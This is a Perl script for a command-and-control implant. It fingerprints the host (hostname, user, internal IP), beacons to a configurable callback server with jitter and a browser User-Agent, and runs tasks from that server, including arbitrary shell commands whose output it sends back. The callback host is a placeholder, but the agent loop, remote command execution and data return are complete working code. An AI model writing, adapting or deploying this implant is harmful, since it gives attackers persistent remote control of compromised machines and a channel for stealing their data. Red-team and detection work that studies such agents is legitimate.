#!/usr/bin/perl
use strict;
use warnings;
use IO::Socket::INET;
use JSON::PP;
use MIME::Base64;
use Cwd;

# Configuration
my $callback_host = '<CALLBACK_HOST>';
my $callback_port = '<CALLBACK_PORT>';
my $callback_path = '<CALLBACK_PATH>';
my $agent_watermark = '<WATERMARK>';

# Generate random 10-character hex agent ID at runtime
srand(time ^ $$ ^ unpack("%L*", `ps axww | gzip -f`));
my $agent_id = sprintf("%010x", int(rand() * 1099511627776) % 1099511627776);

# Agent state
my $sleep_time = 5;
my $jitter_percent = 10;
my $current_directory = Cwd::getcwd();
my $should_terminate = 0;

# Reusable JSON encoder
my $json = JSON::PP->new->utf8->canonical;

# Get initial system information
sub get_init_data {
    my $hostname = `hostname`; chomp($hostname);
    my $username = getpwuid($<) || $<;

    my $internal_ip = '';
    my $sock = IO::Socket::INET->new(
        PeerAddr => '8.8.8.8',
        PeerPort => 53,
        Proto    => 'udp',
    );
    if ($sock) {
        $internal_ip = $sock->sockhost();
        close($sock);
    }

    return {
        hostname     => $hostname,
        username     => $username,
        domain       => '',
        internal_ip  => $internal_ip,
        process      => $0,
        pid          => $$,
        sleep        => $sleep_time,
        jitter       => $jitter_percent,
    };
}

# Send HTTP request
sub send_request {
    my ($beat, $init, $results) = @_;

    print STDERR "[DEBUG] Connecting to $callback_host:$callback_port\n";

    my $sock = IO::Socket::INET->new(
        PeerHost => $callback_host,
        PeerPort => $callback_port,
        Proto    => 'tcp',
        Timeout  => 10,
    );

    unless ($sock) {
        print STDERR "[ERROR] Failed to connect: $!\n";
        return undef;
    }

    print STDERR "[DEBUG] Connected successfully\n";

    # Build request body
    my $body = { beat => $beat };
    $body->{init} = $init if $init;
    $body->{results} = $results if $results && @$results;

    my $body_json = $json->encode($body);
    my $content_length = length($body_json);

    print STDERR "[DEBUG] Beat: $beat\n";
    print STDERR "[DEBUG] Body length: $content_length bytes\n";
    print STDERR "[DEBUG] Body: $body_json\n";
    print STDERR "[DEBUG] Sending request...\n";

    # Send HTTP request
    print $sock join("\r\n",
        "POST $callback_path HTTP/1.1",
        "Host: $callback_host:$callback_port",
        "User-Agent: Mozilla/5.0 (X11; Linux x86_64)",
        "Content-Type: application/json",
        "Content-Length: $content_length",
        "Connection: close",
        "",
        $body_json
    );

    # Read response
    local $/ = undef;
    my $response = <$sock>;
    close($sock);

    print STDERR "[DEBUG] Response length: " . length($response) . " bytes\n";
    print STDERR "[DEBUG] Response:\n$response\n";

    # Parse response body
    return undef unless $response;
    return undef unless $response =~ /\r?\n\r?\n(.+)$/s;

    my $data = eval { $json->decode($1) };
    if ($@) {
        print STDERR "[ERROR] JSON decode failed: $@\n";
    }
    return $data;
}

# Calculate sleep time with jitter
sub calculate_sleep {
    return $sleep_time unless $jitter_percent > 0;
    return $sleep_time + int(rand($sleep_time * $jitter_percent / 100));
}

	

# Command dispatch table
my %COMMANDS = (
    pwd => \&cmd_pwd,
    cd  => \&cmd_cd,
    run => \&cmd_run,
);

# Execute a command using dispatch table
sub execute_command {
    my ($task) = @_;
    my $task_id = $task->{task_id};
    my $command = $task->{command};

    my $handler = $COMMANDS{$command};
    my $result = $handler 
        ? $handler->($task)
        : { command => $command, error => "Unknown command: $command" };
    
    return {
        task_id => $task_id,
        output  => $json->encode($result),
    };
}
	

sub cmd_pwd {
    my ($task) = @_;
    return {
        command => 'pwd',
        path    => $current_directory,	



    };
}

	

sub cmd_cd {
    my ($task) = @_;
    my $path = $task->{path} || '/';
    
    unless (-d $path) {
        return {
            command => 'cd',
            error   => "Directory not found: $path",
        };
    }
    
    $current_directory = Cwd::abs_path($path);
    return {
        command => 'cd',
        path    => $current_directory,
    };
}

	

sub cmd_run {
    my ($task) = @_;
    my $executable = $task->{executable} || '/bin/sh';
    my $args = $task->{args} || '';
    
    my $cmd = $args ? "$executable $args" : $executable;
    my $output = `$cmd 2>&1`;
    my $exit_code = $? >> 8;
    
    return {
        command   => 'run',
        executable => $executable,
        args      => $args,
        stdout    => $output,
        exit_code => $exit_code,
    };
}



	

sub main {
    my $beat = $agent_watermark . $agent_id;
    my $init_data = get_init_data();
    my $first_checkin = 1;
    
    print STDERR "[INFO] Agent starting...\n";
    print STDERR "[INFO] Watermark: $agent_watermark\n";
    print STDERR "[INFO] Agent ID: $agent_id\n";
    print STDERR "[INFO] Beat: $beat\n";
    print STDERR "[INFO] Callback: $callback_host:$callback_port$callback_path\n";
    
    while (!$should_terminate) {
        print STDERR "[INFO] Sending beacon (first_checkin=$first_checkin)...\n";
        
        # Send beacon with init data on first checkin only
        my $response = send_request($beat, $first_checkin ? $init_data : undef, undef);
        $first_checkin = 0;
        
        # Execute tasks if present
        if ($response && $response->{tasks} && @{$response->{tasks}}) {
            my @results = map { execute_command($_) } @{$response->{tasks}};
            send_request($beat, undef, \@results) if @results;
        }
        
        sleep(calculate_sleep());
    }
}


main();
